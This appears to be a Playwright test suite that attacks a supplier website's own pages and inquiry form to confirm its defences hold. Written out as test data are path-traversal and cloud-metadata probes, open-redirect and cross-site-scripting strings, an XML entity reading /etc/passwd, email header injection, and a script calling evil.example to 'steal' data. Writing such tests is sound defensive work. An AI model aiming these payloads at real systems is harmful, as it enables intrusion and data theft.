/** Attacks on the running site. Each test does what an attacker would try and checks that it fails. */
import http from 'node:http';
import { expect, test, type APIRequestContext, type Page } from '@playwright/test';
import { MAIL_PORT, OUTBOX_PORT } from '../../playwright.config';

const inquiry = { name: 'Test Person', email: 'person@example.test', product: 'Nystatin' };
const MAIL_SITE = `http://localhost:${MAIL_PORT}`;
const SCRIPT = '<img src=x onerror=alert(1)><script>alert(1)</script>';

type Email = Record<'subject' | 'text' | 'reply_to' | 'authorization', string> & { to: string[] };

const send = (
  request: APIRequestContext,
  site: string,
  form: Record<string, string>,
  headers: Record<string, string> = {},
) =>
  request.post(`${site}/api/inquiry`, {
    form,
    headers: { origin: site, accept: 'application/json', ...headers },
  });

/** A request with full control over its headers and address, which browsers do not allow. */
const raw = (site: string, options: http.RequestOptions, body = '') =>
  new Promise<{ status: number; headers: http.IncomingHttpHeaders; body: string }>(
    (resolve, reject) => {
      const { hostname, port } = new URL(site);
      const request = http.request({ hostname, port, ...options }, (response) => {
        let text = '';
        response.on('data', (chunk) => (text += String(chunk)));
        response.on('end', () =>
          resolve({ status: response.statusCode ?? 0, headers: response.headers, body: text }),
        );
      });
      request.on('error', reject);
      request.end(body);
    },
  );

/** Opens an address like a browser does, step by step, and fails if a step leads to another website. */
async function follow(site: string, path: string) {
  let answer = await raw(site, { path });
  for (let step = 0; answer.headers.location !== undefined; step++) {
    const next = answer.headers.location;
    expect(new URL(next, site).origin, `${path} forwards to ${next}`).toBe(site);
    expect(next, path).toMatch(/^\/(?![/\\])/);
    expect(step, `steps from ${path}`).toBeLessThan(3);
    answer = await raw(site, { path: next });
  }
  return answer;
}

for (const path of ['/', '/favicon.svg', '/does-not-exist', '/api/inquiry', '/products/nystatin']) {
  test(`security headers on ${path}`, async ({ request }) => {
    const headers = (await request.get(path)).headers();
    expect(headers['content-security-policy']).toContain("default-src 'none'");
    expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
    expect(headers['content-security-policy']).not.toContain('unsafe');
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['x-frame-options']).toBe('DENY');
    expect(headers['strict-transport-security']).toContain('max-age=');
    expect(headers['permissions-policy']).toContain('camera=()');
    expect(headers['x-powered-by']).toBeUndefined();
    expect(headers['set-cookie']).toBeUndefined();
  });
}

test('search engines may list the company address, but not the free one', async ({ baseURL }) => {
  const robots = async (host: string) =>
    (await raw(baseURL!, { path: '/products/nystatin', headers: { host } })).headers[
      'x-robots-tag'
    ];
  expect(await robots('chemexpertz.someone.workers.dev')).toBe('noindex');
  expect(await robots('www.chemexpertz.com')).toBeUndefined();
});

test('hidden files, admin pages and tricks with the address lead nowhere', async ({ baseURL }) => {
  const paths = [
    '/admin',
    '/wp-admin/',
    '/login',
    '/.env',
    '/.env.example',
    '/.git/config',
    '/.git/HEAD',
    '/package.json',
    '/server/entry.mjs',
    '/server/index.mjs',
    '/src/content/partners.yaml',
    '/_astro/',
    '/api/',
    '/_image?href=/favicon.svg&w=100&f=webp',
    '/_image?href=http://169.254.169.254/latest/meta-data',
    '/../package.json',
    '/../../../../etc/passwd',
    '/..%2f..%2fpackage.json',
    '/%2e%2e/%2e%2e/package.json',
    '/_astro/..%5c..%5cpackage.json',
    '/....//....//package.json',
    '//etc/passwd',
    '/%00',
    '/%c0%ae%c0%ae/package.json',
  ];
  for (const path of paths) {
    const answer = await follow(baseURL!, path);
    expect(answer.status, path).toBeGreaterThanOrEqual(400);
    expect(answer.body, path).not.toMatch(/root:|"dependencies"|RESEND|\[core\]/);
  }
});

test('no address of ours forwards a visitor to another website', async ({ baseURL }) => {
  for (const path of [
    '//evil.example',
    '//evil.example/',
    '///evil.example/',
    '/\\evil.example/',
    '/\\/evil.example/',
    '/%2fevil.example/',
    '/%5cevil.example/',
    '/%09/evil.example/',
    '/.//evil.example/',
    '/@evil.example/',
    '/https://evil.example/',
    '//evil.example/%2e%2e/',
    '//evil.example/products/nystatin/',
    '//products/nystatin/',
    '/products//nystatin/',
    '/products/nystatin/?next=//evil.example',
    '/inquiry/sent/?url=https://evil.example',
    '/api/inquiry/?return=https://evil.example',
  ]) {
    await follow(baseURL!, path);
  }
});

test('only the methods the form needs are accepted', async ({ request, baseURL }) => {
  for (const method of ['GET', 'PUT', 'PATCH', 'DELETE']) {
    const answer = await request.fetch('/api/inquiry', { method, headers: { origin: baseURL! } });
    expect(answer.status(), method).toBeGreaterThanOrEqual(400);
  }
});

test('forms sent from another website are refused', async ({ request, baseURL }) => {
  const body = new URLSearchParams(inquiry).toString();
  const post = async (headers: Record<string, string>) => {
    const type = { 'content-type': 'application/x-www-form-urlencoded' };
    const options = { method: 'POST', path: '/api/inquiry', headers: { ...type, ...headers } };
    return (await raw(baseURL!, options, body)).status;
  };
  expect(await post({ origin: 'https://evil.example' })).toBe(403);
  expect(await post({ origin: `${baseURL}.evil.example` })).toBe(403);
  expect(await post({ origin: 'null' })).toBe(403);
  // Browsers also tell how a request relates to the page it came from.
  expect(await post({ 'sec-fetch-site': 'cross-site' })).toBe(403);
  expect(await post({ 'sec-fetch-site': 'same-site', origin: baseURL! })).toBe(403);
  // From our own site it reaches the handler, which answers that email is not set up.
  expect((await send(request, baseURL!, inquiry)).status()).toBe(503);
});

test('a false host name is never repeated in a page or a redirect', async ({ baseURL }) => {
  const headers = { host: 'evil.example', 'x-forwarded-host': 'evil.example' };
  for (const path of ['/', '/products/nystatin', '/does-not-exist']) {
    const answer = await raw(baseURL!, { path, headers });
    expect(answer.body + JSON.stringify(answer.headers), path).not.toContain('evil.example');
  }
});

test('broken and oversized requests get a short answer without technical details', async ({
  request,
  baseURL,
}) => {
  const post = (contentType: string, body: string) =>
    raw(
      baseURL!,
      {
        method: 'POST',
        path: '/api/inquiry',
        headers: { origin: baseURL!, accept: 'application/json', 'content-type': contentType },
      },
      body,
    );
  const answers = [
    await post('multipart/form-data', 'no boundary'),
    await post('multipart/form-data; boundary=x', '--x\r\nbroken'),
    await post('application/json', '{"name":"x"}'),
    await post(
      'application/xml',
      '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><a>&b;</a>',
    ),
  ];
  for (const answer of answers) {
    expect(answer.status).toBeGreaterThanOrEqual(400);
    expect(answer.status).toBeLessThan(500);
    expect(answer.body).not.toMatch(/node_modules|\.mjs|\/Users\/|at .+:\d+:\d+|root:/);
  }
  const huge = await send(request, baseURL!, { ...inquiry, message: 'x'.repeat(200_000) });
  expect(huge.status()).toBe(400);
});

test('values changed in the browser are checked again on the server', async ({
  request,
  baseURL,
}) => {
  const changes = [
    { product: 'Something we do not sell' },
    { product: SCRIPT },
    { email: 'person@example.test, all@example.test' },
    { email: 'person@example.test\r\nBcc: all@example.test' },
    { phone: '<b>1234567</b>' },
    { name: '' },
    { name: 'x'.repeat(101) },
  ];
  for (const change of changes) {
    const answer = await send(request, baseURL!, { ...inquiry, ...change });
    expect(answer.status(), JSON.stringify(change)).toBe(422);
    expect(await answer.json()).toMatchObject({ sent: false });
  }
});

test('text made to overload the checks is answered quickly', async ({ request, baseURL }) => {
  const started = Date.now();
  for (const attack of [
    { phone: '1'.repeat(30_000) + '!' },
    { email: 'a@' + 'a.'.repeat(15_000) },
    { name: ' '.repeat(30_000) },
    { message: '\u202e\u0000'.repeat(8_000) },
    { __proto__x: '1', constructor: '1', 'name[]': '1' },
  ]) {
    await send(request, baseURL!, { ...inquiry, ...attack });
  }
  expect(Date.now() - started).toBeLessThan(2_000);
});

/** Fails when a page shows a dialog or gains an element that came from the attacker. */
async function expectNoInjection(page: Page, act: () => Promise<unknown>) {
  let dialogs = 0;
  page.on('dialog', async (dialog) => {
    dialogs++;
    await dialog.dismiss();
  });
  await act();
  await page.waitForTimeout(300);
  expect(dialogs).toBe(0);
  expect(await page.locator('img[src="x"], [onerror], [onload], iframe').count()).toBe(0);
}

test('code in the address or in saved data is shown as text or ignored, never run', async ({
  page,
}) => {
  const code = encodeURIComponent(SCRIPT);
  await expectNoInjection(page, async () => {
    await page.goto(`/?q=${code}`);
    await expect(page.locator('#catalogue-search')).toHaveValue(SCRIPT);
    await page.goto(`/?product=${code}&request=${code}#contact`);
    await page.goto(`/#${code}`);
    await page.evaluate((name) => {
      sessionStorage.setItem('inquiry-products', JSON.stringify([{ name, quantity: name }]));
    }, SCRIPT);
    await page.reload();
    await expect(page.locator('#inquiry-list li')).toHaveCount(0);
    await page.evaluate(() => sessionStorage.setItem('inquiry-products', '{"broken":'));
    await page.reload();
    await expect(page.locator('#inquiry-bar')).toBeHidden();
  });
});

test('even a script that gets into a page is stopped by the browser', async ({ page }) => {
  await page.goto('/');
  const result = await page.evaluate(async () => {
    const blocked: string[] = [];
    addEventListener('securitypolicyviolation', (event) => blocked.push(event.violatedDirective));
    const inline = document.createElement('script');
    inline.textContent = 'window.hacked = true';
    document.body.append(inline);
    const outside = document.createElement('script');
    outside.src = 'https://evil.example/steal.js';
    document.body.append(outside);
    await fetch('https://evil.example/?stolen').catch(() => undefined);
    await new Promise((resolve) => setTimeout(resolve, 200));
    return { blocked, hacked: 'hacked' in window };
  });
  expect(result.hacked).toBe(false);
  expect(result.blocked).toEqual(
    expect.arrayContaining(['script-src-elem', 'script-src-elem', 'connect-src']),
  );
});

test('the site cannot be shown inside another website', async ({ page, baseURL }) => {
  // The other website is the second test server: a different address for the browser. Its page shows
  // two frames, one with a page of its own, which must appear, and one with ours.
  await page.route('**/trap*', (route) =>
    route.fulfill({
      contentType: 'text/html',
      body: route.request().url().endsWith('/trap-own')
        ? '<p id="home">A page of the other website</p>'
        : `<iframe src="/trap-own"></iframe><iframe src="${baseURL}/"></iframe>`,
    }),
  );
  await page.goto(`${MAIL_SITE}/trap`);
  const home = (frame: number) => page.locator('iframe').nth(frame).contentFrame().locator('#home');
  await expect(home(0)).toBeVisible();
  // Firefox does not answer questions about a frame it has refused: no answer counts as not shown.
  const answer = home(1)
    .count()
    .catch(() => 0);
  expect(await Promise.race([answer, page.waitForTimeout(2500).then(() => 0)])).toBe(0);
});

test('visiting leaves no cookies, and links to other websites reveal nothing', async ({ page }) => {
  await page.goto('/');
  await page.goto('/products/nystatin');
  expect(await page.context().cookies()).toEqual([]);
  await page.goto('/');
  const unsafe = await page
    .locator('a[target="_blank"]')
    .evaluateAll(
      (links) => links.filter((link) => !/noopener/.test((link as HTMLAnchorElement).rel)).length,
    );
  expect(unsafe).toBe(0);
});

test('without JavaScript the form leads to an honest page', async ({ browser, baseURL }) => {
  const page = await browser.newPage({ javaScriptEnabled: false });
  await page.goto(`${baseURL}/#contact`);
  await page.locator('[name="name"]').fill('Test Person');
  await page.locator('[name="email"]').fill('person@example.test');
  await page.getByRole('button', { name: 'Send inquiry' }).click();
  await expect(page.getByRole('heading', { level: 1 })).toHaveText('Message not sent');
  await page.close();
});

test.describe('with email set up', () => {
  // One visitor may send five messages in ten minutes, so these attacks share one story.
  test('the form can neither be turned into a spam machine nor be flooded', async ({ request }) => {
    const outbox = async () =>
      (await (await request.get(`http://localhost:${OUTBOX_PORT}`)).json()) as Email[];

    // 1. A robot that fills in the hidden field: nothing is sent.
    const robot = await send(request, MAIL_SITE, { ...inquiry, fax: '12345' });
    expect(robot.status()).toBe(400);
    expect(await outbox()).toHaveLength(0);

    // 2. Somebody tries to add receivers and code through the text fields.
    const attack = await send(request, MAIL_SITE, {
      ...inquiry,
      name: 'Eve\r\nBcc: everyone@example.test',
      company: SCRIPT,
      message: `Hello\u202e${SCRIPT}\nBcc: everyone@example.test`,
    });
    expect(attack.status()).toBe(200);
    const [email] = await outbox();
    expect(email?.to).toEqual(['office@example.test']);
    expect(email?.reply_to).toBe('person@example.test');
    expect(email?.subject).not.toMatch(/[\r\n]/);
    expect(email?.text).not.toContain('\u202e'); // a mark that shows text backwards
    expect(Object.keys(email ?? {}).sort()).toEqual(
      ['authorization', 'from', 'reply_to', 'subject', 'text', 'to'].sort(), // no html, cc or bcc
    );
    // The visitor's answer holds no secret and no code.
    expect(await attack.text()).not.toMatch(/test-key|office@example\.test|<script>/);

    // 3. A flood: after five messages the visitor has to wait, also with a false address.
    const answers = [];
    for (let count = 0; count < 8; count++) {
      const answer = await send(request, MAIL_SITE, inquiry, {
        'x-forwarded-for': `203.0.113.${count}`,
      });
      answers.push(answer.status());
    }
    expect(answers).toEqual([200, 200, 200, 200, 429, 429, 429, 429]);
    expect(await outbox()).toHaveLength(5);
  });
});
